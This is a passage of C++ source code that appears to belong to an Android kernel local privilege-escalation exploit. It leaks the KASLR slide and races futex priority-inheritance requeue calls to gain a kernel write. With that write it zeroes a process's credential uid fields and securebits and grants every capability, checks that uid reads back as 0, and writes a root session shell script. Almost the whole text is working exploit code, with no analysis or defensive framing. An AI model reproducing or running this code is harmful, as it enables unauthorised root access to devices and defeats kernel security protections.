                uint64_t cred = 0;
                if (!read_u64(fd, request.target, &cred) || !is_kernel_ptr(cred)) {
                    return false;
                }
                uint8_t zero_uid[32]{};
                if (!write_bytes(fd, cred + state().layout.cred_uid_off.value_or(0), zero_uid,
                                 sizeof(zero_uid))) {
                    return false;
                }
                const uint32_t zero_secbits = 0;
                if (!write_bytes(fd, cred + state().layout.cred_securebits_off.value_or(0),
                                 &zero_secbits, sizeof(zero_secbits))) {
                    return false;
                }
                const uint64_t full = ~0ULL;
                const uint32_t slots = state().layout.caps_slots.value_or(0);
                for (uint32_t i = 0; i < slots && i < 5; i++) {
                    if (!write_bytes(fd, cred + state().layout.cred_caps_off.value_or(0) +
                                             8 + static_cast<uintptr_t>(i) * 8,
                                     &full, sizeof(full))) {
                        return false;
                    }
                }
                uint32_t uid = 1;
                const ssize_t uid_read =
                        configfs_read_once(fd, cred + state().layout.cred_uid_off.value_or(0), &uid,
                                           sizeof(uid));
                if (uid_read != static_cast<ssize_t>(sizeof(uid)) || uid != 0) {
                    return false;
                }
                return true;
            }
            return false;
        }

        bool store_runtime_state(const profile::TargetProfile &profile,
                                 const profile::SigreturnLayout &layout) {
            if (state().layout_published.load(std::memory_order_acquire)) {
                return layout_equal(state().layout, layout);
            }
            state().layout = layout;
            state().image_base =
                    profile.image_text_base(kernel::KIMAGE_TEXT_BASE) + state().slide;
            state().layout_published.store(true, std::memory_order_release);
            return true;
        }
    } // namespace

    int32_t SigreturnStackRoute::prepare() noexcept {
        if (!layout_valid(layout)) return fail(30, EINVAL);
        if (state().layout_published.load(std::memory_order_acquire) &&
            !layout_equal(state().layout, layout)) {
            return fail(31, EINVAL);
        }
        status.code = ROUTE_RETRYABLE;
        return 0;
    }

    RouteStatus SigreturnStackRoute::execute() noexcept {
        if (!request || !race) return status;
        if (state().image_base == 0) {
            /* The slide hook must run before the first write. */
            (void) fail(31, EINVAL);
            status.code = ROUTE_DIRTY_FAILURE;
            return status;
        }
        if (!install_channel(race, &calls, &successes)) {
            (void) fail(33, errno);
            status.code = ROUTE_RETRYABLE;
            return status;
        }
        if (!apply_request(state().channel_fd, *request)) {
            (void) fail(34, errno);
            status.code = ROUTE_RETRYABLE;
            return status;
        }
        status.code = ROUTE_OK;
        status.step = 0;
        status.error_number = 0;
        return status;
    }

    void SigreturnStackRoute::disarm() noexcept {
        race->consumer_go.store(0);
        if (race->consumer_inflight.load() != 0) {
            for (int32_t i = 0; i < 2000 && race->consumer_inflight.load() != 0; i++) {
                usleep(1000);
            }
            consumer_stuck = race->consumer_inflight.load() != 0;
        }
        status.kernel_disarmed = !consumer_stuck;
    }

    void SigreturnStackRoute::destroy() noexcept {
        bool restored = true;
        for (size_t fd = 0; fd < stdio_backup.size(); fd++) {
            if (stdio_backup[fd].valid() &&
                dup2(stdio_backup[fd].get(), static_cast<int32_t>(fd)) < 0) {
                restored = false;
            }
        }
        status.userspace_clean = restored ? 1 : 0;
        if (!restored) {
            status.code = ROUTE_DIRTY_FAILURE;
            status.error_number = errno;
        } else if (status.code != ROUTE_OK && status.kernel_disarmed) {
            status.code = ROUTE_FALLBACK_SAFE;
        }
    }

    namespace {
        /* Custom waiter entry for the sigreturn middleware. It mirrors the
         * generic waiter sequence but runs the vregs route instead of the
         * RouteController, so waiter_thread stays byte-identical. */
        void *sigreturn_waiter_thread(void *arg) {
            auto *race = static_cast<race::PiRace *>(arg);
            support::disable_rseq_for_thread();
            const int32_t tid = static_cast<int32_t>(syscall(SYS_gettid));
            race->waiter_tid.store(tid);
            if (support::futex_op(&race->chain_futex, FUTEX_LOCK_PI, 0, nullptr,
                                  nullptr, 0) != 0) {
                pr_error("sigreturn waiter lock chain errno=%d\n", errno);
            }
            race->waiter_ready.store(1);
            while (!race->owner_started.load()) {
                usleep(session::g_exploit_session.profile
                               .race_state_poll_interval_us());
            }
            struct timespec timeout {};
            clock_gettime(CLOCK_MONOTONIC, &timeout);
            const uint64_t wait_ns =
                    static_cast<uint64_t>(session::g_exploit_session.profile
                                                  .race_route_wait_ms()) *
                    1000000ULL;
            timeout.tv_sec += static_cast<time_t>(wait_ns / 1000000000ULL);
            timeout.tv_nsec += static_cast<long>(wait_ns % 1000000000ULL);
            if (timeout.tv_nsec >= 1000000000L) {
                timeout.tv_sec++;
                timeout.tv_nsec -= 1000000000L;
            }
            race->waiter_waiting.store(1);
            support::futex_op(&race->wait_futex, FUTEX_WAIT_REQUEUE_PI, 0, &timeout,
                              &race->target_futex, 0);
            reserve_standard_io();
            SigreturnStackRoute context(
                race, race->request, session::g_exploit_session.profile,
                session::g_exploit_session.profile.sigreturn_layout(),
                standard_io_backup_snapshot());
            (void) run_route_lifecycle(context);
            race->route_status = context.status;
            race->route_done.store(1);
            support::futex_op(&race->chain_futex, FUTEX_UNLOCK_PI, 0, nullptr,
                              nullptr, 0);
            while (!race->owner_chain_done.load()) {
                usleep(session::g_exploit_session.profile
                               .race_state_poll_interval_us());
            }
            return nullptr;
        }
    } // namespace

    /* ---- Middleware policy hooks (Android execution units) ---- */
    bool sigreturn_prepare(session::ExploitSession &session) {
        const profile::SigreturnLayout layout = session.profile.sigreturn_layout();
        if (!layout_valid(layout)) {
            pr_error("sigreturn layout invalid\n");
            return false;
        }
        if (state().layout_published.load(std::memory_order_acquire)) {
            return layout_equal(state().layout, layout);
        }
        const sigreturn::SlideLeakConfig config{
            .image_text_base = static_cast<uintptr_t>(
                session.profile.image_text_base(kernel::KIMAGE_TEXT_BASE)),
            .futex_wake_off = layout.futex_wake_off.value_or(0),
            .futex_wake_size = layout.futex_wake_size.value_or(0),
            .kaslr_align = layout.kaslr_align.value_or(0),
        };
        const std::optional<uintptr_t> slide = sigreturn::leak_kaslr_slide(config);
        if (!slide) {
            pr_error("sigreturn KASLR slide leak failed\n");
            return false;
        }
        state().slide = *slide;
        if (!store_runtime_state(session.profile, layout)) return false;
        pr_success("sigreturn slide=%016zx text_base=%016zx\n",
                   static_cast<size_t>(state().slide),
                   static_cast<size_t>(state().image_base));
        return true;
    }

    bool sigreturn_write_handoff(session::ExploitSession &session) {
        (void) session;
        const std::string &path = config::runtime_config_snapshot().root_script_path;
        const std::string &log = config::runtime_config_snapshot().ksu_log_path;
        const std::string &home = config::runtime_config_snapshot().home_dir;
        char script[1536];
        const int32_t n = snprintf(
            script, sizeof(script),
            "#!/system/bin/sh\n"
            "HOME_DIR='%s'\n"
            "LOG='%s'\n"
            "if [ -x \"$HOME_DIR/session.sh\" ]; then\n"
            "  exec \"$HOME_DIR/session.sh\"\n"
            "fi\n"
            "echo \"[*] session start uid=$(id -u) enforce=$(getenforce)\" >\"$LOG\"\n"
            "chmod 644 \"$LOG\" 2>/dev/null\n"
            "setenforce 1 2>>\"$LOG\"\n"
            "echo \"[*] session done enforce=$(getenforce)\" >>\"$LOG\"\n",
            home.c_str(), log.c_str());
        if (n <= 0 || static_cast<size_t>(n) >= sizeof(script)) return false;
        support::UniqueFd fd(open(path.c_str(), O_WRONLY | O_CREAT | O_TRUNC, 0755));
        if (!fd.valid()) {
            pr_warning("sigreturn session script open failed errno=%d\n", errno);
            return false;
        }
        if (write(fd.get(), script, static_cast<size_t>(n)) != n) return false;
        fd.reset();
        chmod(path.c_str(), 0755);
        pr_info("sigreturn session script written path=%s\n", path.c_str());
        return true;
    }

    void sigreturn_finalize(session::ExploitSession &session) {
        (void) session;
        if (state().channel_fd >= 0) {
            close(state().channel_fd);
            state().channel_fd = -1;
        }
        /* The holder, the stack table and the candidate fds stay for the
         * process lifetime: an open file may still reference the table. */
    }
} // namespace lsprivilege::route::sigreturn_stack
#endif // !defined(__ANDROID__)

namespace lsprivilege::route {
#if defined(__ANDROID__)
    uintptr_t sigreturn_find_task(pid_t pid) {
        return sigreturn_stack::find_task_by_pid(pid);
    }

    uintptr_t sigreturn_image_address(uint64_t image_offset) {
        return sigreturn_stack::image_alias(image_offset);
    }

    bool sigreturn_is_kernel_address(uintptr_t value) {
        return value >= 0xffff000000000000ULL;
    }

    namespace {
        /* Local race lifecycle: the sigreturn module starts the same
         * owner/consumer workers but owns the trigger and join order, so the
         * generic run_main_route_threads stays byte-identical. */
        void reset_sigreturn_race(race::PiRace &race) {
            race.wait_futex = 0;
            race.target_futex = 0;
            race.chain_futex = 0;
            race.waiter_ready.store(0, std::memory_order_relaxed);
            race.waiter_waiting.store(0, std::memory_order_relaxed);
            race.owner_started.store(0, std::memory_order_relaxed);
            race.owner_chain_done.store(0, std::memory_order_relaxed);
            race.owner_stop.store(0, std::memory_order_relaxed);
            race.route_done.store(0, std::memory_order_relaxed);
            race.waiter_tid.store(0, std::memory_order_relaxed);
            race.consumer_go.store(0, std::memory_order_relaxed);
            race.consumer_stop.store(0, std::memory_order_relaxed);
            race.consumer_calls.store(0, std::memory_order_relaxed);
            race.consumer_success.store(0, std::memory_order_relaxed);
            race.consumer_inflight.store(0, std::memory_order_relaxed);
            race.route_delay_usec.store(0, std::memory_order_relaxed);
            race.fast_repair.store(0, std::memory_order_relaxed);
            race.main_cpu = config::runtime_config_snapshot().main_cpu;
            race.consumer_cpu = config::runtime_config_snapshot().consumer_cpu;
            race.request = nullptr;
            race.route_status = RouteStatus{.code = ROUTE_RETRYABLE};
        }

        RouteStatus trigger_sigreturn_race(race::PiRace &race,
                                           const profile::TargetProfile &profile) {
            while (!race.waiter_waiting.load() || !race.owner_started.load()) {
                usleep(profile.race_state_poll_interval_us());
            }
            usleep(profile.race_setup_settle_us());
            errno = 0;
            (void) support::futex_op(&race.wait_futex, FUTEX_CMP_REQUEUE_PI, 1,
                                     reinterpret_cast<void *>(1), &race.target_futex, 0);
            struct timespec started {};
            clock_gettime(CLOCK_MONOTONIC, &started);
            const double timeout_ms =
                    static_cast<double>(profile.race_route_done_timeout_ms());
            while (!race.route_done.load()) {
                if (runtime_time::runtime_elapsed_ms(&started) >= timeout_ms) {
                    return RouteStatus{.code = ROUTE_DIRTY_FAILURE,
                                       .step = 21,
                                       .error_number = ETIMEDOUT};
                }
                usleep(profile.race_state_poll_interval_us());
            }
            return race.route_status;
        }
    } // namespace

    Status sigreturn_attack_write(session::ExploitSession &exploit_session,
                                  const memory::WriteRequest &request) {
        race::PiRace &race = exploit_session.race;
        reset_sigreturn_race(race);
        race.request = &request;
        int32_t error = race.consumer_owner.start(race::consumer_thread, &race);
        if (error == 0) error = race.owner_owner.start(race::owner_thread, &race);
        if (error == 0)
            error = race.waiter_owner.start(sigreturn_stack::sigreturn_waiter_thread,
                                            &race);
        if (error) {
            pr_warning("sigreturn PI thread creation failed errno=%d\n", error);
            race.consumer_stop.store(1);
            race.owner_stop.store(1);
            if (race.owner_owner.joinable()) (void) race.owner_owner.join();
            if (race.consumer_owner.joinable()) (void) race.consumer_owner.join();
            return false;
        }
        RouteStatus status = trigger_sigreturn_race(race, exploit_session.profile);
        race.consumer_stop.store(1);
        race.owner_stop.store(1);
        const int32_t waiter_error =
                race.waiter_owner.joinable() ? race.waiter_owner.join() : 0;
        const int32_t owner_error =
                race.owner_owner.joinable() ? race.owner_owner.join() : 0;
        const int32_t consumer_error =
                race.consumer_owner.joinable() ? race.consumer_owner.join() : 0;
        const int32_t join_error =
                waiter_error ? waiter_error : (owner_error ? owner_error : consumer_error);
        if (join_error != 0) {
            pr_warning("sigreturn PI worker join errno=%d\n", join_error);
            status.code = ROUTE_DIRTY_FAILURE;
            status.error_number = join_error;
            status.kernel_disarmed = 0;
            return false;
        }
        return status.code == ROUTE_OK;
    }

    route::RouteStatus do_sigreturn_fake_lock_route(
        const memory::WriteRequest *request) {
        reserve_standard_io();
        const std::array<int32_t, 3> &backup = standard_io_backup_snapshot();
        sigreturn_stack::SigreturnStackRoute context(
            &session::g_exploit_session.race, request,
            session::g_exploit_session.profile,
            session::g_exploit_session.profile.sigreturn_layout(), backup);
        const route::RouteStatus status = run_route_lifecycle(context);
        pr_info("sigreturn route done calls=%d success=%d status=%d clean=%d/%d "
                "step=%d errno=%d\n",
                context.calls, context.successes, context.status.code,
                context.status.userspace_clean, context.status.kernel_disarmed,
                context.status.step, context.status.error_number);
        return status;
    }
#else
    Status sigreturn_attack_write(session::ExploitSession &,
                                  const memory::WriteRequest &) {
        return false;
    }

    uintptr_t sigreturn_image_address(uint64_t) { return 0; }

    uintptr_t sigreturn_find_task(pid_t) { return 0; }

    bool sigreturn_is_kernel_address(uintptr_t value) {
        return value >= 0xffff000000000000ULL;
    }

    route::RouteStatus do_sigreturn_fake_lock_route(
        const memory::WriteRequest *request) {
        (void) request;
        return RouteStatus{.code = ROUTE_UNSUPPORTED};
    }
#endif
} // namespace lsprivilege::route
